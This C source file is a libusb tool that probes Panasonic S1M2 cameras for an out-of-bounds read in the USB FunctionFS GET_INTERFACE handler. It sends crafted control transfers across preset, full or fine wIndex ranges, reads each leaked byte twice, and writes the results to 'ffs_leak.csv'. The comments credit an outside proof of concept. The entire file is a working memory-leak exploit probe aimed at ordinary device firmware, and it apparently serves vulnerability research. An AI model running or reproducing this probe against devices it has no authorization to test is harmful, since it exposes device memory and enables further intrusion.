// ffs_probe.c — S1M2 FunctionFS F2 越界读探测（只读）
// 依据: Yooglery S1RM2 POC + 维护者 S1M2 官方源码核验
//   F2: GET_INTERFACE (bmRequestType=0x81, bRequest=0x0A, wValue=0, wIndex=0x0100*n, wLength=1)
// 用法: ./ffs_probe [timeout_ms [full|points|fine start_hex end_hex]]；--help 显示帮助
// 编译: clang -I/opt/homebrew/opt/libusb/include/libusb-1.0 -L/opt/homebrew/lib -lusb-1.0 -o ffs_probe ffs_probe.c
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <limits.h>
#include <stdint.h>
#ifndef FFS_PROBE_CLI_ONLY
#include <libusb.h>
#endif

enum scan_mode { SCAN_POINTS, SCAN_FULL, SCAN_FINE };
struct probe_args {
    int timeout_ms;
    enum scan_mode mode;
    unsigned fine_start, fine_end;
};

static int parse_unsigned(const char *text, int base, unsigned long limit,
                          unsigned long *value) {
    char *end;
    if (!text[0] || strchr("+- \t\n\r", text[0])) return 0;
    errno = 0;
    unsigned long parsed = strtoul(text, &end, base);
    if (errno || *end || parsed > limit) return 0;
    *value = parsed;
    return 1;
}

/* 0=valid, 1=help, 2=invalid; validates before any libusb call. */
static int parse_args(int argc, char **argv, struct probe_args *args) {
    unsigned long timeout, start, end;
    *args = (struct probe_args){500, SCAN_POINTS, 0, 0};
    if (argc == 2 && (!strcmp(argv[1], "--help") || !strcmp(argv[1], "-h")))
        return 1;
    if (argc > 1) {
        if (!parse_unsigned(argv[1], 10, INT_MAX, &timeout) || timeout == 0)
            return 2;
        args->timeout_ms = (int)timeout;
    }
    if (argc > 2) {
        if (!strcmp(argv[2], "full")) args->mode = SCAN_FULL;
        else if (!strcmp(argv[2], "points")) args->mode = SCAN_POINTS;
        else if (!strcmp(argv[2], "fine")) args->mode = SCAN_FINE;
        else return 2;
    }
    if (args->mode == SCAN_FINE) {
        if (argc != 5 ||
            !parse_unsigned(argv[3], 16, UINT16_MAX, &start) ||
            !parse_unsigned(argv[4], 16, UINT16_MAX, &end) || start > end)
            return 2;
        args->fine_start = (unsigned)start;
        args->fine_end = (unsigned)end;
    } else if (argc > 3) return 2;
    return 0;
}

#ifndef FFS_PROBE_CLI_ONLY
static int g_timeout_ms = 500;

static void usage(FILE *out, const char *program) {
    fprintf(out, "Usage: %s [timeout_ms [points|full|fine start_hex end_hex]]\n"
                 "Default: 500 ms, seven preset points. full: wIndex 0000..ff00, step 0100.\n"
                 "fine: inclusive 16-bit hexadecimal wIndex range, step 1. CSV: ffs_leak.csv.\n"
                 "Timeout must be 1..%d ms. --help exits without USB initialization.\n",
            program, INT_MAX);
}

static void note(const char *s) { fprintf(stderr, "[*] %s\n", s); fflush(stderr); }

static void dump_one(libusb_device_handle *h, uint16_t wi, FILE *csv) {
    unsigned char b1 = 0xFF, b2 = 0xFF;
    int r1 = libusb_control_transfer(h, 0x81, 0x0A, 0x0000, wi, &b1, 1, g_timeout_ms);
    int r2 = libusb_control_transfer(h, 0x81, 0x0A, 0x0000, wi, &b2, 1, g_timeout_ms);
    if (r1 == 1 && r2 == 1)
        printf("0x%04x : 0x%02x  0x%02x%s\n", wi, b1, b2, b1 == b2 ? "  stable" : "");
    else if (r1 == 1)
        printf("0x%04x : 0x%02x  %s\n", wi, b1, libusb_error_name(r2));
    else if (r2 == 1)
        printf("0x%04x : %s  0x%02x\n", wi, libusb_error_name(r1), b2);
    else
        printf("0x%04x : %s  %s\n", wi, libusb_error_name(r1), libusb_error_name(r2));
    if (csv) {
        char s1[16], s2[16];
        snprintf(s1, sizeof(s1), r1 == 1 ? "0x%02x" : "-", b1);
        snprintf(s2, sizeof(s2), r2 == 1 ? "0x%02x" : "-", b2);
        fprintf(csv, "0x%04x,%s,%s\n", wi, s1, s2);
    }
    fflush(stdout);
}

int main(int argc, char **argv) {
    struct probe_args args;
    int parsed = parse_args(argc, argv, &args);
    if (parsed != 0) {
        if (parsed == 2) fprintf(stderr, "Invalid arguments.\n");
        usage(parsed == 1 ? stdout : stderr, argv[0]);
        return parsed == 1 ? 0 : 2;
    }
    g_timeout_ms = args.timeout_ms;
    setvbuf(stdout, NULL, _IOLBF, 0);
    if (libusb_init(NULL) != 0) { note("libusb_init failed"); return 1; }

    libusb_device **list;
    ssize_t n = libusb_get_device_list(NULL, &list);
    if (n < 0) { note("device list failed"); return 1; }

    libusb_device *dev = NULL;
    for (ssize_t i = 0; i < n; i++) {
        struct libusb_device_descriptor dd;
        if (libusb_get_device_descriptor(list[i], &dd) == 0 && dd.idVendor == 0x04DA) {
            dev = list[i];
            printf("found %04x:%04x bus=%d addr=%d\n", dd.idVendor, dd.idProduct,
                   libusb_get_bus_number(dev), libusb_get_device_address(dev));
        }
    }
    if (!dev) { note("no Panasonic device"); return 1; }

    struct libusb_config_descriptor *cfg = NULL;
    if (libusb_get_active_config_descriptor(dev, &cfg) == 0 && cfg) {
        for (int i = 0; i < cfg->bNumInterfaces; i++) {
            const struct libusb_interface_descriptor *id = &cfg->interface[i].altsetting[0];
            printf("  if%d: class=0x%02x sub=0x%02x proto=0x%02x eps=%d\n",
                   id->bInterfaceNumber, id->bInterfaceClass, id->bInterfaceSubClass,
                   id->bInterfaceProtocol, id->bNumEndpoints);
        }
    }

    libusb_device_handle *h = NULL;
    int r = libusb_open(dev, &h);
    if (r != 0) { note(libusb_error_name(r)); return 1; }

    FILE *csv = fopen("ffs_leak.csv", "w");
    if (csv) fprintf(csv, "wIndex,pass1,pass2\n");
    if (args.mode == SCAN_FULL) {
        note("full scan 0x0000..0xFF00 step 0x100, two reads per point");
        for (uint32_t wi = 0; wi <= 0xFF00; wi += 0x100)
            dump_one(h, (uint16_t)wi, csv);
    } else if (args.mode == SCAN_FINE) {
        fprintf(stderr, "[*] fine scan wIndex step 1, 0x%04x..0x%04x inclusive, two reads per point\n", args.fine_start, args.fine_end);
        for (uint32_t wi = args.fine_start; wi <= args.fine_end; wi++)
            dump_one(h, (uint16_t)wi, csv);
    } else {
        const uint16_t pts[] = {0x0000, 0x0100, 0x0300, 0x0a00, 0x1000, 0x4000, 0xFF00};
        for (size_t i = 0; i < sizeof(pts) / sizeof(pts[0]); i++)
            dump_one(h, pts[i], csv);
    }
    if (csv) fclose(csv);
    libusb_close(h);
    libusb_free_device_list(list, 1);
    libusb_exit(NULL);
    note("done");
    return 0;
}

#endif /* FFS_PROBE_CLI_ONLY */
